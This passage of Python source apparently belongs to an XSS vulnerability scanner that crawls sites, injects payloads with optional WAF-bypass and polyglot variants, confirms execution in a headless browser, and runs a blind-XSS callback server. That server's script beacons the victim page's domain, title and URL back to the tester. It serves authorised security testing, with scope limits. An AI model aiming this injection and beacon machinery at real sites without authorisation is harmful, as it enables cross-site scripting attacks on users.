        for k, v in obj.items():
            out += json_leaf_paths(v, path + (k,))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            out += json_leaf_paths(v, path + (i,))
    elif isinstance(obj, (str, int, float, bool)):
        display = ""
        for part in path:
            display += f"[{part}]" if isinstance(part, int) else (
                f".{part}" if display else str(part))
        out.append((path, display or "$"))
    return out


def json_set_leaf(template, path, value):
    obj = copy.deepcopy(template)
    if not path:
        return value
    cur = obj
    for part in path[:-1]:
        cur = cur[part]
    cur[path[-1]] = value
    return obj


def perform_login(client: Client, login_url: str, username: str, password: str,
                  success_text: str = "", user_field: str = "",
                  pass_field: str = "") -> tuple[bool, str]:
    """Login otomatis akun test milik user: ambil form + CSRF hidden field,
    submit, verifikasi sukses. Kredensial tidak pernah dicatat/dilaporkan.
    Captcha/MFA tidak di-bypass — dilaporkan sebagai terblokir."""
    resp = client.request("GET", login_url)
    if resp.status == 0:
        return False, f"halaman login gagal diakses: {resp.error}"
    if re.search(r"(recaptcha|hcaptcha|captcha|one-time|otp|mfa|2fa)",
                 resp.body, re.I):
        return False, "login terblokir captcha/MFA — login manual lalu pakai cookie env"
    parser = PageParser(resp.url)
    try:
        parser.feed(resp.body)
    except Exception:
        pass
    form = None
    for f in parser.forms:
        if any(t == "password" for t, _ in f.fields.values()):
            form = f
            break
    if form is None:
        return False, "form login (field password) tidak ditemukan"
    data = {n: v for n, (t, v) in form.fields.items()
            if t not in ("submit", "button", "file", "image", "reset")}
    pw_name = pass_field or next(
        n for n, (t, _) in form.fields.items() if t == "password")
    user_name = user_field or next(
        (n for n, (t, _) in form.fields.items()
         if t in ("text", "email", "tel") and
         re.search(r"(user|email|login|name|account)", n, re.I)),
        next((n for n, (t, _) in form.fields.items()
              if t in ("text", "email")), "username"))
    data[user_name] = username
    data[pw_name] = password
    if form.method == "GET":
        sep = "&" if "?" in form.action else "?"
        resp2 = client.request("GET", form.action + sep +
                               urllib.parse.urlencode(data))
    else:
        resp2 = client.request("POST", form.action, data=data)
    if resp2.status == 0:
        return False, f"submit login gagal: {resp2.error}"
    if success_text:
        ok = success_text in resp2.body
        return ok, ("login sukses (success-text ditemukan)" if ok
                    else "login gagal (success-text tidak ditemukan)")
    still_login = bool(re.search(r'type=["\']password["\']', resp2.body, re.I))
    moved = urllib.parse.urlparse(resp2.url).path != \
        urllib.parse.urlparse(login_url).path
    ok = (not still_login) and (moved or bool(re.search(
        r"(logout|signout|dashboard|welcome|selamat datang)", resp2.body, re.I)))
    return ok, ("login sukses (sesi cookie tersimpan di scanner)" if ok
                else "login tampaknya gagal (masih di form login / kredensial salah)")


class Scanner:
    def __init__(self, client: Client, args):
        self.client = client
        self.args = args
        self.findings: list[dict] = []
        self.observations: list[dict] = []
        self.pages: dict[str, str] = {}   # url -> body (crawled)
        self.targets: list[Target] = []
        self._target_keys: set = set()
        self.skipped_dangerous: list[str] = []
        self.params_done = 0  # progres untuk GUI
        self.login_status = "tidak diminta"
        self.api_endpoints: list[str] = []

    def opt(self, name, default=None):
        return getattr(self.args, name, default)

    # -- collection ------------------------------------------------------
    def add_target(self, t: Target):
        if getattr(self.args, "param", None) and t.param != self.args.param:
            return
        if t.key() not in self._target_keys:
            self._target_keys.add(t.key())
            self.targets.append(t)

    def collect_from_url(self, url: str):
        p = urllib.parse.urlparse(url)
        params = dict(urllib.parse.parse_qsl(p.query, keep_blank_values=True))
        for name in params:
            base = {k: v for k, v in params.items() if k != name}
            self.add_target(Target("GET", url, name, base, url))

    def collect_json(self, url: str, template, method: str = "POST"):
        for path, display in json_leaf_paths(template):
            self.add_target(Target(method.upper(), url, display, {}, url,
                                   kind="json", json_template=template,
                                   json_path=path))

    def collect_from_page(self, url: str, body: str) -> PageParser:
        parser = PageParser(url)
        try:
            parser.feed(body)
        except Exception:
            pass
        for form in parser.forms:
            # form login tidak diinjeksi (risiko lockout akun) — login otomatis
            # adalah jalur resminya; field CSRF juga dilewati.
            if any(t == "password" for t, _ in form.fields.values()):
                continue
            testable = {n: v for n, (t, v) in form.fields.items()
                        if t not in ("password", "file", "submit", "button",
                                     "checkbox", "radio", "image", "reset")
                        and not CSRF_FIELD.search(n)}
            defaults = {n: (v or "test") for n, (t, v) in form.fields.items()
                        if t not in ("submit", "button", "file", "image", "reset")}
            for name in testable:
                base = {k: v for k, v in defaults.items() if k != name}
                if form.method == "GET":
                    sep = "&" if "?" in form.action else "?"
                    full = form.action + sep + urllib.parse.urlencode({**base, name: "test"})
                    self.add_target(Target("GET", full, name, base, url))
                else:
                    self.add_target(Target("POST", form.action, name, base, url))
        for name, itype in parser.orphan_inputs:
            if itype in ("password", "file", "submit", "button", "checkbox",
                         "radio", "image", "reset"):
                continue
            if CSRF_FIELD.search(name):
                continue
            sep = "&" if "?" in url else "?"
            full = url.split("#")[0] + sep + urllib.parse.urlencode({name: "test"})
            self.add_target(Target("GET", full, name, {}, url))
        return parser

    def collect_hidden_params(self, url: str, mined: list[str]):
        """Parameter yang tidak ditautkan: hasil mining JS + wordlist umum.
        Probe canary di test_target menyaring yang tidak direfleksikan."""
        if not getattr(self.args, "deep", True):
            return
        existing = set(dict(urllib.parse.parse_qsl(
            urllib.parse.urlparse(url).query, keep_blank_values=True)))
        names = [n for n in dict.fromkeys(mined)
                 if n not in existing and not CSRF_FIELD.search(n)][:12]
        names += [n for n in COMMON_HIDDEN_PARAMS
                  if n not in existing and n not in names][:24]
        base_url = url.split("#")[0]
        sep = "&" if "?" in base_url else "?"
        for name in names:
            if getattr(self, "_hidden_targets", 0) >= 160:
                return
            self._hidden_targets = getattr(self, "_hidden_targets", 0) + 1
            full = base_url + sep + urllib.parse.urlencode({name: "test"})
            self.add_target(Target("GET", full, name, {}, url,
                                   origin="hidden"))

    def discover_robots_sitemap(self, seeds: list[str], queue: list):
        if not getattr(self.args, "deep", True) or self.args.no_crawl:
            return
        origins = []
        for s in seeds:
            p = urllib.parse.urlparse(s)
            origin = f"{p.scheme}://{p.netloc}"
            if origin not in origins:
                origins.append(origin)
        for origin in origins[:3]:
            sitemaps = [origin + "/sitemap.xml"]
            resp = self.client.request("GET", origin + "/robots.txt")
            if resp.status == 200 and resp.body:
                for line in resp.body.splitlines():
                    m = re.match(r"\s*(?:Disallow|Allow)\s*:\s*(/\S*)",
                                 line, re.I)
                    if m and "*" not in m.group(1):
                        queue.append((origin + m.group(1), 1))
                    m = re.match(r"\s*Sitemap\s*:\s*(\S+)", line, re.I)
                    if m:
                        sitemaps.append(m.group(1))
            for sm in sitemaps[:3]:
                if not self.client.in_scope(sm):
                    continue
                resp = self.client.request("GET", sm)
                if resp.status == 200 and resp.body:
                    for loc in re.findall(r"<loc>\s*([^<\s]+)\s*</loc>",
                                          resp.body)[:40]:
                        if self.client.in_scope(loc):
                            queue.append((loc, 1))

    def crawl(self, seeds: list[str]):
        queue = [(s, 0) for s in seeds]
        self.discover_robots_sitemap(seeds, queue)
        seen: set[str] = set()
        while queue and len(self.pages) < self.args.max_pages and not self.client.cancelled:
            url, depth = queue.pop(0)
            norm = url.split("#")[0]
            if norm in seen or not self.client.in_scope(norm):
                continue
            seen.add(norm)
            if DANGEROUS_PATH.search(urllib.parse.urlparse(norm).path):
                self.skipped_dangerous.append(norm)
                continue
            resp = self.client.request("GET", norm)
            if resp.status == 0:
                self.observations.append({"url": norm, "note": f"crawl gagal: {resp.error}"})
                continue
            self.pages[norm] = resp.body
            self.collect_from_url(norm)
            parser = self.collect_from_page(norm, resp.body)
            for purl in parser.param_urls:
                if self.client.in_scope(purl):
                    self.collect_from_url(purl)
            mined: list[str] = []
            for script in parser.scripts:
                for m in MINED_PARAM_RE.finditer(script):
                    mined.append(m.group(1) or m.group(2))
                for m in SCRIPT_URL_RE.finditer(script):
                    full = urllib.parse.urljoin(
                        norm, m.group(1).replace("\\u0026", "&"))
                    if self.client.in_scope(full):
                        self.collect_from_url(full)
                        if depth < self.args.depth and not self.args.no_crawl \
                                and full.split("#")[0] not in seen:
                            queue.append((full.split("#")[0], depth + 1))
            self.collect_hidden_params(norm, mined)
            self.findings += dom_indications(norm, parser.scripts, resp.body)
            for ep in discover_api_endpoints(parser.scripts):
                full = urllib.parse.urljoin(norm, ep)
                if full not in self.api_endpoints:
                    self.api_endpoints.append(full)
                    if self.client.in_scope(full):
                        self.collect_from_url(full)
            # external same-scope JS: DOM indication only, capped
            for src in parser.script_srcs[:5]:
                if self.client.in_scope(src):
                    js = self.client.request("GET", src)
                    if js.body:
                        self.findings += dom_indications(src, [js.body])
                        for ep in discover_api_endpoints([js.body]):
                            full = urllib.parse.urljoin(norm, ep)
                            if full not in self.api_endpoints:
                                self.api_endpoints.append(full)
            if depth < self.args.depth and not self.args.no_crawl:
                for link in parser.links:
                    link = link.split("#")[0]
                    if link.startswith(("http://", "https://")) and self.client.in_scope(link):
                        self.collect_from_url(link)
                        if link not in seen:
                            queue.append((link, depth + 1))
        if self.api_endpoints:
            self.observations.append({
                "note": "endpoint API terdeteksi dari JS (kandidat --json): "
                        + ", ".join(self.api_endpoints[:10])})

    # -- injection -------------------------------------------------------
    def send(self, t: Target, value: str, pre_encode: bool = False,
             extra_headers: dict | None = None) -> tuple[Response, str]:
        if pre_encode:  # double-encode: server yang decode dua kali
            value = urllib.parse.quote(value, safe="")
        if t.kind == "json":
            payload_obj = json_set_leaf(t.json_template, t.json_path, value)
            return self.client.request(
                t.method, t.url,
                raw_body=json.dumps(payload_obj).encode(),
                content_type="application/json",
                extra_headers=extra_headers), t.url
        params = {**t.base_params, t.param: value}
        if t.method == "GET":
            p = urllib.parse.urlparse(t.url)
            url = urllib.parse.urlunparse(p._replace(
                query=urllib.parse.urlencode(params, quote_via=urllib.parse.quote)))
            return self.client.request("GET", url,
                                       extra_headers=extra_headers), url
        return self.client.request(t.method, t.url, data=params,
                                   extra_headers=extra_headers), t.url

    def _record_finding(self, t, payload, interaction, technique, context,
                        attr, survived, resp, poc_url, token, encoding,
                        reflected_kind):
        # dedupe sink yang sama: hidden-parameter wordlist bisa menemukan
        # refleksi yang sama lewat nama parameter lain (server membaca
        # beberapa alias) — satu finding per method+path+konteks cukup,
        # parameter eksplisit diuji lebih dulu sehingga yang dipertahankan
        path = urllib.parse.urlparse(poc_url).path
        ctx = context + (f"[{attr}]" if attr else "")
        for old in self.findings:
            if t.origin == "hidden" \
                    and old.get("verdict") == "REFLECTION-CONFIRMED" \
                    and old.get("method") == t.method \
                    and urllib.parse.urlparse(old.get("url", "")).path == path \
                    and old.get("context", "").split(" via ")[0] == ctx \
                    and old.get("param") != t.param:
                return None
        stored = False
        if t.method in ("POST", "PUT", "PATCH"):
            for check_url in {t.page_url, t.url}:
                again = self.client.request("GET", check_url)
                if payload in again.body:
                    stored = True
                    break
        at = resp.body.lower().find(token.lower())
        snippet = " ".join(resp.body[max(0, at - 60):
                                     at + len(token) + 160].split()) if at >= 0 else ""
        finding = {
            "verdict": "REFLECTION-CONFIRMED",
            "type": "stored" if stored else "reflected",
            "method": t.method,
            "url": poc_url,
            "param": t.param,
            "context": context + (f"[{attr}]" if attr else "")
                       + (f" via {t.kind}" if t.kind != "form" else ""),
            "payload": payload,
            "interaction_required": interaction,
            "browser_execution": "not_tested",
            "severity_candidate": (
                "Medium candidate (butuh interaksi user)" if interaction else
                "High candidate (auto-exec; nilai akhir tergantung auth/data korban)"),
            "evidence": {
                "technique": technique,
                "encoding": encoding,
                "probe_survived_chars": "".join(sorted(survived)),
                "payload_reflected": reflected_kind,
                "http_status": resp.status,
                "snippet": snippet[:300],
                "stored_recheck": stored if t.method != "GET" else None,
            },
            "reproduction": reproduction(t, payload, poc_url),
            "_target": t, "_token": token,
        }
        self.findings.append(finding)
        return finding

    def _try_payloads(self, t, triples, token, context, attr, survived,
                      encoding="normal", pre_encode=False):
        for payload, interaction, technique in triples:
            if self.client.cancelled or self.client.budget_exhausted:
                return None
            resp, poc_url = self.send(t, payload, pre_encode=pre_encode)
            kind = fuzzy_reflected(resp.body, payload, token)
            # polyglot/custom panjang: fuzzy terlalu longgar (token muncul
            # berkali-kali, marker dari bagian ter-escape bisa ikut terhitung)
            # — wajib verbatim/case-normalized sebagai bukti.
            if technique.startswith(("polyglot", "custom")) \
                    and kind == "variant-normalized":
                kind = None
            if kind:
                return self._record_finding(
                    t, payload, interaction, technique, context, attr,
                    survived, resp, poc_url, token, encoding, kind)
        return None

    def _send_blind(self, t, context, attr):
        template = self.opt("blind_url")
        if not template:
            return None
        token = "bx" + secrets.token_hex(5)
        payload, interaction, technique = blind_payloads(
            context, attr, template, token)[0]
        resp, poc_url = self.send(t, payload)
        if resp.status in (404, 405, 410):
            self.observations.append({
                "url": t.url, "param": t.param,
                "note": f"blind payload tidak dicatat sebagai finding: "
                        f"endpoint menjawab HTTP {resp.status}"})
            return None
        script_url, hit_url = blind_urls(template, token)
        finding = {
            "verdict": "BLIND-SENT",
            "type": "blind",
            "method": t.method,
            "url": poc_url,
            "param": t.param,
            "context": context + (f"[{attr}]" if attr else ""),
            "payload": payload,
            "interaction_required": interaction,
            "browser_execution": "menunggu callback blind",
            "severity_candidate": "Belum terkonfirmasi — tunggu hit callback; "
                                  "script hit = JS execution di browser korban/admin",
            "evidence": {"technique": technique, "blind_token": token,
                         "callback_script": script_url, "callback_hit": hit_url,
                         "http_status": resp.status},
            "reproduction": reproduction(t, payload, poc_url) +
                            f" Lalu cek callback untuk token {token}.",
            "_target": t, "_token": token,
        }
        self.findings.append(finding)
        return finding

    def test_target(self, t: Target):
        self.params_done += 1
        token = "hx" + secrets.token_hex(4)
        waf = bool(self.opt("waf_bypass"))
        probe = f"{token}START{PROBE_CHARS}END{token}"
        resp, _ = self.send(t, probe)
        if resp.status == 0:
            self.observations.append({"url": t.url, "param": t.param,
                                      "note": f"probe gagal: {resp.error}"})
            return
        blocked = resp.status in (403, 406, 429, 501)
        found = probe_survivors(resp.body, token)
        context, attr, survived = "unknown", None, set(PROBE_CHARS)
        if found is not None:
            idx, survived = found
            context, attr = classify_context(resp.body, idx)
            ctype = " ".join(v for k, v in resp.headers.items()
                             if k.lower() == "content-type")
            if t.kind == "json" and ("json" in ctype or
                                     resp.body.lstrip()[:1] in "{["):
                context = "json_value"
        elif not blocked:
            resp2, _ = self.send(t, token)
            if token not in resp2.body:
                # tidak terefleksi: bisa jadi stored/blind saja
                self._send_blind(t, "unknown", None)
                return
            idx = resp2.body.find(token)
            context, attr = classify_context(resp2.body, idx)
            survived = set()
            if not (waf or self.opt("polyglot") or self.opt("custom_payloads")):
                self.observations.append({
                    "url": t.url, "param": t.param, "context": context,
                    "note": "canary terefleksi tapi probe karakter tidak utuh "
                            "(encoding/filter) — belum terbukti exploitable"})
                self._send_blind(t, context, attr)
                return
        else:
            self.observations.append({
                "url": t.url, "param": t.param,
                "note": f"probe diblokir HTTP {resp.status} (WAF?) — "
                        "mencoba varian bypass/polyglot/custom/blind"})

        standard = [(p, i, "standard-context")
                    for p, i in build_payloads(context, attr, survived, token)]
        finding = self._try_payloads(t, standard, token, context, attr, survived)
        if not finding and waf:
            finding = self._try_payloads(
                t, waf_variants(context, attr, token), token, context, attr,
                survived)
        if not finding and self.opt("polyglot"):
            finding = self._try_payloads(
                t, polyglot_payloads(token), token, context, attr, survived)
        if not finding and self.opt("custom_payloads"):
            finding = self._try_payloads(
                t, custom_payloads(self.opt("custom_payloads"), token),
                token, context, attr, survived)
        if not finding and waf:
            # double-encoding: probe + payload di-encode dua kali di transport
            resp3, _ = self.send(t, probe, pre_encode=True)
            found3 = probe_survivors(resp3.body, token)
            if found3 is not None:
                idx3, survived3 = found3
                ctx3, attr3 = classify_context(resp3.body, idx3)
                triples = ([(p, i, "double-encode+standard") for p, i in
                            build_payloads(ctx3, attr3, survived3, token)] +
                           [(p, i, "double-encode+" + tech) for p, i, tech in
                            waf_variants(ctx3, attr3, token)[:6]])
                finding = self._try_payloads(
                    t, triples, token, ctx3, attr3, survived3,
                    encoding="double-url-encode", pre_encode=True)
        if not finding:
            if standard or waf:
                self.observations.append({
                    "url": t.url, "param": t.param, "context": context,
                    "note": "payload standar" + ("+bypass/polyglot/custom"
                            if waf else "") +
                            " tidak terefleksi executable (filter/WAF/encoding) "
                            "— SUSPECTED, uji manual"})
            self._send_blind(t, context, attr)

    def test_headers(self, seeds: list[str]):
        """Reflected + blind XSS via header (User-Agent, Referer, XFF, dll).
        Header sering masuk log/admin panel — jalur blind klasik."""
        names = self.opt("header_names") or HEADER_XSS_DEFAULT
        blind_sent_hosts: set[tuple] = set()  # blind header cukup 1x per host+header
        for seed in seeds[:3]:
            for name in names:
                if self.client.cancelled or self.client.budget_exhausted:
                    return
                self.params_done += 1
                token = "hx" + secrets.token_hex(4)
                probe = f"{token}START{PROBE_CHARS.replace(chr(10), ' ')}END{token}"
                resp = self.client.request("GET", seed,
                                           extra_headers={name: probe})
                t = Target("GET", seed, f"header:{name}", {}, seed, kind="header")
                found = probe_survivors(resp.body, token) if resp.body else None
                confirmed = None
                if found is not None:
                    idx, survived = found
                    context, attr = classify_context(resp.body, idx)
                    triples = [(p, i, "header-reflected") for p, i in
                               build_payloads(context, attr, survived, token)]
                    if self.opt("waf_bypass"):
                        triples += [(p, i, "header+" + tech) for p, i, tech in
                                    waf_variants(context, attr, token)[:6]]
                    for payload, interaction, technique in triples:
                        if "\n" in payload or "\r" in payload:
                            continue
                        r2 = self.client.request(
                            "GET", seed, extra_headers={name: payload})
                        kind = fuzzy_reflected(r2.body, payload, token)
                        if kind:
                            confirmed = self._record_finding(
                                t, payload, interaction, technique,
                                f"header[{name}]:" + context, attr, survived,
                                r2, seed, token, "header-value", kind)
                            break
                blind_key = (urllib.parse.urlparse(seed).netloc, name)
                if not confirmed and self.opt("blind_url") \
                        and blind_key not in blind_sent_hosts:
                    blind_sent_hosts.add(blind_key)
                    btoken = "bx" + secrets.token_hex(5)
                    payload, interaction, technique = blind_payloads(
                        "html_text", None, self.opt("blind_url"), btoken)[0]
                    r3 = self.client.request("GET", seed,
                                             extra_headers={name: payload})
                    script_url, hit_url = blind_urls(self.opt("blind_url"), btoken)
                    self.findings.append({
                        "verdict": "BLIND-SENT", "type": "blind-header",
                        "method": "GET", "url": seed, "param": f"header:{name}",
                        "context": f"header[{name}]", "payload": payload,
                        "interaction_required": interaction,
                        "browser_execution": "menunggu callback blind",
                        "severity_candidate": "Belum terkonfirmasi — payload di "
                            "header, tunggu hit callback dari log/admin panel",
                        "evidence": {"technique": "blind-via-header+" + technique,
                                     "blind_token": btoken,
                                     "callback_script": script_url,
                                     "callback_hit": hit_url,
                                     "http_status": r3.status},
                        "reproduction": f"curl -i '{seed}' -H \"{name}: {payload}\""
                                        f" lalu cek callback token {btoken}.",
                        "_target": t, "_token": btoken})

    def run(self, seeds: list[str]):
        for s in seeds:
            self.collect_from_url(s)
            if getattr(self.args, "data", None):
                data = dict(urllib.parse.parse_qsl(self.args.data, keep_blank_values=True))
                for name in data:
                    base = {k: v for k, v in data.items() if k != name}
                    self.add_target(Target("POST", s, name, base, s))
            if self.opt("json_template") is not None:
                self.collect_json(s, self.opt("json_template"),
                                  self.opt("json_method", "POST") or "POST")
        login_url = self.opt("login_url")
        if login_url and self.opt("login_username") is not None:
            ok, detail = perform_login(
                self.client, login_url, self.opt("login_username") or "",
                self.opt("login_password") or "",
                self.opt("login_success_text") or "",
                self.opt("login_user_field") or "",
                self.opt("login_pass_field") or "")
            self.login_status = detail
            self.observations.append({"url": login_url, "note": "login: " + detail})
        self.crawl(seeds)
        for t in list(self.targets):
            if self.client.cancelled:
                self.observations.append({"note": "scan dihentikan user (Stop)"})
                break
            if self.client.budget_exhausted:
                self.observations.append({"note": "budget request habis, "
                                                  "sebagian target belum diuji"})
                break
            self.test_target(t)
        if self.opt("header_xss") and not self.client.cancelled:
            self.test_headers(seeds)
        # blind: tunggu + cek callback bila admin endpoint diberikan
        wait = float(self.opt("blind_wait", 0) or 0)
        if wait > 0 and any(f["verdict"] == "BLIND-SENT" for f in self.findings):
            if self.client.cancel_event:
                self.client.cancel_event.wait(min(wait, 120))
            else:
                time.sleep(min(wait, 120))
        if self.opt("blind_admin_url"):
            upgraded = check_blind_hits(
                self.findings, self.opt("blind_admin_url"),
                self.opt("blind_admin_token") or "")
            if upgraded:
                self.observations.append(
                    {"note": f"blind callback: {upgraded} finding terkonfirmasi"})


def check_blind_hits(findings: list[dict], admin_url: str,
                     admin_token: str) -> int:
    """Poll callback server bawaan; upgrade BLIND-SENT bila token kena hit.
    via script-exec/js = eksekusi JS; via img = render HTML saja."""
    url = admin_url.rstrip("/")
    if not url.endswith("/hits"):
        url += "/hits"
    if admin_token:
        url += "?admin=" + urllib.parse.quote(admin_token)
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            hits = json.loads(resp.read(MAX_BODY).decode()).get("hits", [])
    except Exception:
        return 0
    by_token: dict[str, list[dict]] = {}
    for h in hits:
        by_token.setdefault(h.get("token", ""), []).append(h)
    upgraded = 0
    for f in findings:
        if f["verdict"] != "BLIND-SENT":
            continue
        token = f["evidence"].get("blind_token", "")
        token_hits = by_token.get(token, [])
        if not token_hits:
            continue
        vias = {h.get("via", "") for h in token_hits}
        js_exec = bool(vias & {"script-exec", "js", "script-fetch"})
        f["verdict"] = "BLIND-CONFIRMED" if js_exec else "BLIND-RENDER-CONFIRMED"
        f["browser_execution"] = (
            "callback hit via " + ", ".join(sorted(vias)) +
            (" (eksekusi JS terbukti)" if js_exec else " (render HTML terbukti)"))
        f["evidence"]["callback_hits"] = [
            {k: h.get(k) for k in ("time", "via", "domain", "title", "referer")}
            for h in token_hits[:5]]
        f["severity_candidate"] = (
            "High candidate (blind XSS terkonfirmasi callback; nilai akhir "
            "tergantung siapa yang membuka halaman admin/korban)")
        upgraded += 1
    return upgraded


# ------------------------------------------------------------ blind server
BLIND_HITS: list[dict] = []
BLIND_LOCK = threading.Lock()
BLIND_ADMIN_TOKEN = ""
_GIF_1PX = base64.b64decode(
    "R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==")


def _record_hit(token: str, via: str, handler) -> None:
    if not re.fullmatch(r"[A-Za-z0-9_-]{4,64}", token or ""):
        return
    q = urllib.parse.parse_qs(urllib.parse.urlparse(handler.path).query)
    hit = {
        "token": token, "via": via, "time": int(time.time()),
        "ip": handler.client_address[0],
        "user_agent": (handler.headers.get("User-Agent") or "")[:200],
        "referer": (handler.headers.get("Referer") or "")[:300],
        "domain": (q.get("d") or [""])[0][:200],
        "title": (q.get("t") or [""])[0][:200],
        "url": (q.get("u") or [""])[0][:300],
    }
    with BLIND_LOCK:
        BLIND_HITS.append(hit)
        del BLIND_HITS[:-1000]  # cap memori
    print(f"[blind] hit token={token} via={via} domain={hit['domain'] or '-'}",
          flush=True)


class BlindHandler(BaseHTTPRequestHandler):
    server_version = "HEMKEL-Blind"

    def log_message(self, *a):
        pass

    def _send(self, code, body: bytes, ctype: str):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        m = re.fullmatch(r"/c/([A-Za-z0-9_-]{4,64})\.js", parsed.path)
        if m:  # script callback: catat fetch + beacon balik dgn domain/title
            token = m.group(1)
            _record_hit(token, "script-fetch", self)
            js = ("(function(){try{var i=new Image();"
                  f"i.src='/hit/{token}?via=script-exec&d='+"
                  "encodeURIComponent(document.domain)+'&t='+"
                  "encodeURIComponent(document.title)+'&u='+"
                  "encodeURIComponent(location.href);}catch(e){}})();")
            # path relatif salah origin bila script dimuat cross-origin:
            # pakai origin script ini sendiri
            host = self.headers.get("Host", "")
            scheme = "https" if self.headers.get("X-Forwarded-Proto") == "https" else "http"
            js = js.replace("'/hit/", f"'{scheme}://{host}/hit/")
            return self._send(200, js.encode(), "application/javascript")
        m = re.fullmatch(r"/hit/([A-Za-z0-9_-]{4,64})", parsed.path)
        if m:
            q = urllib.parse.parse_qs(parsed.query)
            _record_hit(m.group(1), (q.get("via") or ["img"])[0][:20], self)
            return self._send(200, _GIF_1PX, "image/gif")
        if parsed.path == "/hits":
            q = urllib.parse.parse_qs(parsed.query)
            given = (q.get("admin") or [""])[0]
            if not BLIND_ADMIN_TOKEN or not hmac_compare(given, BLIND_ADMIN_TOKEN):
                return self._send(401, b'{"error":"admin token salah"}',
                                  "application/json")
            with BLIND_LOCK:
                body = json.dumps({"hits": list(BLIND_HITS)}).encode()
            return self._send(200, body, "application/json")
        if parsed.path == "/":
            return self._send(200, b"HEMKEL blind callback: ok\n", "text/plain")
        return self._send(404, b"not found\n", "text/plain")


def hmac_compare(a: str, b: str) -> bool:
    import hmac as _hmac
    return _hmac.compare_digest(a, b)


def create_blind_server(port: int = 8890, host: str = "127.0.0.1",
                        admin_token: str | None = None) -> ThreadingHTTPServer:
    global BLIND_ADMIN_TOKEN
    BLIND_ADMIN_TOKEN = admin_token or secrets.token_hex(16)
    return ThreadingHTTPServer((host, port), BlindHandler)



def reproduction(t: Target, payload: str, poc_url: str) -> str:
    if t.kind == "json":
        body = json.dumps(json_set_leaf(t.json_template, t.json_path, payload))
        return (f"curl -i -X {t.method} '{t.url}' "
                f"-H 'Content-Type: application/json' --data '{body}' "
                "(tambah header auth test account sendiri bila perlu)")
    if t.kind == "header":
        name = t.param.split(":", 1)[-1]
        return f"curl -i '{t.url}' -H \"{name}: {payload}\""
    if t.method == "GET":
        return f"Buka URL PoC di browser (sesi test account): {poc_url}"
    data = urllib.parse.urlencode({**t.base_params, t.param: payload})
    return (f"curl -i -X {t.method} '{t.url}' --data '{data}' "
            "(tambah header auth test account sendiri bila perlu), "
            "lalu buka halaman hasil di browser.")


# ------------------------------------------------------- browser verification
def browser_verify(findings: list[dict], timeout_ms: int = 8000) -> str:
    """Upgrade REFLECTION-CONFIRMED -> EXECUTION-CONFIRMED via Playwright.
    Return status string. Dialog alert(token) = bukti eksekusi."""
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return ("Playwright tidak terpasang — eksekusi browser NOT TESTED. "
                "Install: pip install playwright && playwright install chromium")
    todo = [f for f in findings if f["verdict"] == "REFLECTION-CONFIRMED"
            and f.get("_target") is not None and f["_target"].kind == "form"]
    if not todo:
        return "tidak ada finding refleksi untuk diverifikasi browser"
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True)
        for f in todo:
            token, t = f["_token"], f["_target"]
            page = browser.new_page()
            dialogs: list[str] = []
            page.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))
            try:
                if t.method == "GET":
                    page.goto(f["url"], timeout=timeout_ms, wait_until="load")
                else:
                    fields = "".join(
                        f'<input type="hidden" name="{html_mod.escape(k, quote=True)}" '
                        f'value="{html_mod.escape(v, quote=True)}">'
                        for k, v in {**t.base_params, t.param: f["payload"]}.items())
                    page.set_content(
                        f'<form id="f" method="POST" action="{html_mod.escape(t.url, quote=True)}">'
                        f'{fields}</form><script>document.getElementById("f").submit()</script>')
                    page.wait_for_load_state("load", timeout=timeout_ms)
                page.wait_for_timeout(700)
                if f["interaction_required"]:
                    page.mouse.move(200, 200)
                    page.keyboard.press("Tab")
                    page.wait_for_timeout(500)
            except Exception as e:
                f["browser_execution"] = f"error: {type(e).__name__}"
                page.close()
                continue
            if any(token in d for d in dialogs):
                f["verdict"] = "EXECUTION-CONFIRMED"
                f["browser_execution"] = f"dialog alert('{token}') tertangkap headless Chromium"
            else:
                f["browser_execution"] = "dialog tidak muncul (payload terefleksi, eksekusi belum terbukti)"
            page.close()
        browser.close()
    return f"{len(todo)} finding dicek di headless Chromium"


# ------------------------------------------------------------------- reports
def public(finding: dict) -> dict:
    return {k: v for k, v in finding.items() if not k.startswith("_")}


def write_reports(out_dir: Path, meta: dict, findings: list[dict],
                  observations: list[dict]) -> dict:
    out_dir.mkdir(parents=True, exist_ok=True)
    pub = [public(f) for f in findings]
    (out_dir / "report.json").write_text(json.dumps(
        {"meta": meta, "findings": pub, "observations": observations},
        indent=2, ensure_ascii=False), encoding="utf-8")

    lines = [f"# HEMKEL XSS Hunter — laporan", "",
             f"- Target: {', '.join(meta['targets'])}",
             f"- Scope host: {', '.join(meta['scope'])}",
             f"- Request terkirim: {meta['requests']} | halaman di-crawl: {meta['pages']} "
             f"| parameter diuji: {meta['params_tested']}",
             f"- Browser verification: {meta['browser']}", ""]
    if meta.get("login"):
        lines.append(f"- Login: {meta['login']}")
    if meta.get("api_endpoints_discovered"):
        lines.append("- Endpoint API terdeteksi: "
                     + ", ".join(meta["api_endpoints_discovered"][:10]))
    lines.append("")
    confirmed = [f for f in pub if f["verdict"] in (
        "REFLECTION-CONFIRMED", "EXECUTION-CONFIRMED",
        "BLIND-CONFIRMED", "BLIND-RENDER-CONFIRMED")]
    blind_sent = [f for f in pub if f["verdict"] == "BLIND-SENT"]
    dom = [f for f in pub if f["verdict"] == "DOM-INDICATION"]
    lines += [f"## Verdict: {len(confirmed)} finding terkonfirmasi, "
              f"{len(blind_sent)} blind terkirim (menunggu callback), "
              f"{len(dom)} indikasi DOM", ""]
    if not pub:
        lines.append("NO CONFIRMED FINDINGS pada permukaan yang diuji. "
                     "Bukan bukti target aman — cek observasi & cakupan di bawah.")
    for i, f in enumerate(pub, 1):
        lines += [f"### {i}. [{f['verdict']}] {f['type']} XSS — {f['method']} "
                  f"`{f['param'] or '-'}` @ {f['context']}",
                  f"- URL: {f['url']}",
                  f"- Payload: `{f['payload']}`",
                  f"- Interaksi user: {'ya' if f['interaction_required'] else 'tidak (auto-exec)'}",
